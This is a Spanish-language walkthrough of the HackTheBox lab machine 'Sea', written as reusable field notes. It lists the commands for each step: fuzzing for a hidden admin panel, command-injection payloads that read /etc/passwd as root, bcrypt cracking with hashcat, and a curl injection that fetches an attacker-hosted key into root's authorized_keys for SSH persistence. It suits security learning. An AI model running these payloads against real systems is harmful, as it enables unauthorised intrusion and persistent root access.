# Writeup — HTB "Sea" (a limpiar al rehacer la máquina)

> ⚠️ Notas de campo: limpiar al rehacer la máquina (IPs, nombres, rutas
> específicas del lab). El flujo es genérico y sirve de plantilla.

## Resumen del vector
Máquina Linux con un **dashboard de administración web que corre como root y
ejecuta comandos del sistema**. Encadenando fuzzing → inyección de comandos →
crackeo de hashes → escritura de clave SSH → acceso root → flag.

## Paso a paso
1. **Descubrir el panel (fuzzing)** — `wfuzz` (wfuzz.md):
       wfuzz -c -t 200 --hc=404 -w <diccionario> http://sea.htb/FUZZ
   Encuentra la ruta del dashboard de admin oculto.

2. **Detectar inyección (Burp Suite)** — la petición del dashboard revela que el
   parámetro se pasa a un comando del sistema. Interceptas con Burp y pruebas
   inyección.

3. **Confirmar RCE como root**:
       cat /etc/passwd; whoami # |
   El `#` comenta el operador que añade la app. `whoami` → `root`.

4. **Obtener y crackear hashes de usuarios** — se extraen hashes (p.ej. desde la
   app/DB). Son **bcrypt**:
       hashcat -m 3200 -O hash /usr/share/wordlists/rockyou.txt
   (ver hashcat.md). Se obtiene la contraseña en claro.

5. **Acceso root persistente vía SSH (inyección)** — generas tu clave:
       ssh-keygen -t ed25519 -f ./id_rsa
   La sirves con `python3 -m http.server 80` (http-server.md) y la inyectas en el
   dashboard (que corre como root):
       cat /etc/passwd; curl http://TU_IP/id_rsa.pub -o /root/.ssh/authorized_keys #
   Ahora `ssh root@sea.htb` entra sin password.

6. **Cambiar password de root y leer flag**:
       passwd root          # desde la shell root vía SSH
       cat /root/root.txt   # (o la ruta de la flag)

## Herramientas usadas (enlaces)
- Fuzzing: wfuzz.md
- Listener/reverse shell: nc-listener.md
- Tratamiento de consola: tty-upgrade.md
- Crackeo: hashcat.md
- Inyección de comandos: command-injection.md
- Transferencia de la clave: http-server.md
- Túneles/verificación de puertos: ssh-tunneling.md

## Lecciones
- Un dashboard que "corre comandos" como root es RCE trivial: priorízalo.
- bcrypt es lento de crackear → confirma el modo (`-m 3200`) y usa GPU.
- authorized_keys como vector de persistencia: escribir en el de root da SSH root
  sin tocar el password.
